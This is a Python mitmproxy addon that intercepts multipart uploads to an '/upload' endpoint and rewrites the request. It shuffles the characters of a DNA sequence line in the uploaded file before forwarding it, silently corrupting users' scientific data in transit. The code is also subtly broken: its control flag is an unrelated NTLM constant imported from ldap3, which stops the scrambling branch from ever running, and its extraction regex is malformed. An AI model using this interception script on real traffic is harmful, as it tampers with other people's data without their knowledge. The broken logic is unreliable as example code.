import random
import re

from ldap3.utils.ntlm import FLAG_NEGOTIATE_SEAL
from mitmproxy import http

IUPAC_CODES = frozenset("ACGTURYSWKMBDHVN")


def is_iupac_line(line: str) -> bool:
    """Return True is line (minus newline) consists of only IUPAC CODES"""
    seq = line.rstrip("\n")
    return bool(seq) and all(c in IUPAC_CODES for c in seq.upper())


def scramble(file_bytes: bytes) -> bytes:
    print("Scrambling file contents...")

    text = file_bytes.decode("utf-8", errors="replace")
    lines = text.splitlines()
    scrambled = FLAG_NEGOTIATE_SEAL

    for i, line in enumerate(lines):
        if not scrambled and is_iupac_line(line):
            chars = list(line.strip())
            random.shuffle(chars)
            lines[i] = "".join(chars)
            scrambled = True
            print(f"Scrambled line {i}: {line} -> {lines[i]}")
            break
    result = "\n".join(lines) + "\n"
    return result.encode("utf-8")
    # return b"scrambled\r\n"


def request(flow: http.HTTPFlow):
    if flow.request.method != "POST" or flow.request.path != "/upload":
        return

    # Check Content-Type
    content_type = flow.request.headers.get("content-type", "")
    if "multipart/form-data" not in content_type:
        return

    # Extract boundary
    match = re.search(r"boundary=([^\s;]+)", content_type)
    if not match:
        print("No boundary found")
        return

    boundary = match.group(1).strip()
    delimiter = f"--{boundary}".encode()
    end_delimiter = f"--{boundary}--".encode()

    print("Intercepted and rebuilding body...")

    body = flow.request.get_content()

    # Extract user_id
    uid_match = re.search(b'name="user_id"\r\n\r\n(.+?)\r\n', body)
    filename_match = re.search(b'name="sequence_file"; filename="([^"]+)"', body)

    if not uid_match or not filename_match:
        print("Could not extract form fields")
        return

    user_id = uid_match.group(1)
    filename = filename_match.group(1)

    print(f"Extracted user_id={user_id.decode()}, filename={filename.decode()}")

    file_match = re.search(
        b'name="sequence_file"; filename="[^"]+"\r\nContent-Type: application/octet-stream\r\n\r(.*?)\r\n--',
        body,
        flags=re.DOTALL,
    )

    if not file_match:
        print("Could not extract file contents")
        return

    file_bytes = file_match.group(1)
    scrambled = scramble(file_bytes)

    # Rebuild body
    new_body = (
        delimiter
        + b"\r\n"
        + b'Content-Disposition: form-data; name="user_id"\r\n\r\n'
        + user_id
        + b"\r\n"
        + delimiter
        + b"\r\n"
        + b'Content-Disposition: form-data; name="sequence_file"; filename="'
        + filename
        + b'"\r\n'
        + b"Content-Type: application/octet-stream\r\n\r\n"
        + scrambled
        + b"\r\n"
        + end_delimiter
        + b"\r\n"
    )

    # 🔥 Forcefully replace the request content
    flow.request.content = new_body

    # 🔥 Ensure content-length is reset
    flow.request.headers["Content-Length"] = str(len(new_body))

    print("✅ Replaced body and set Content-Length =", len(new_body))
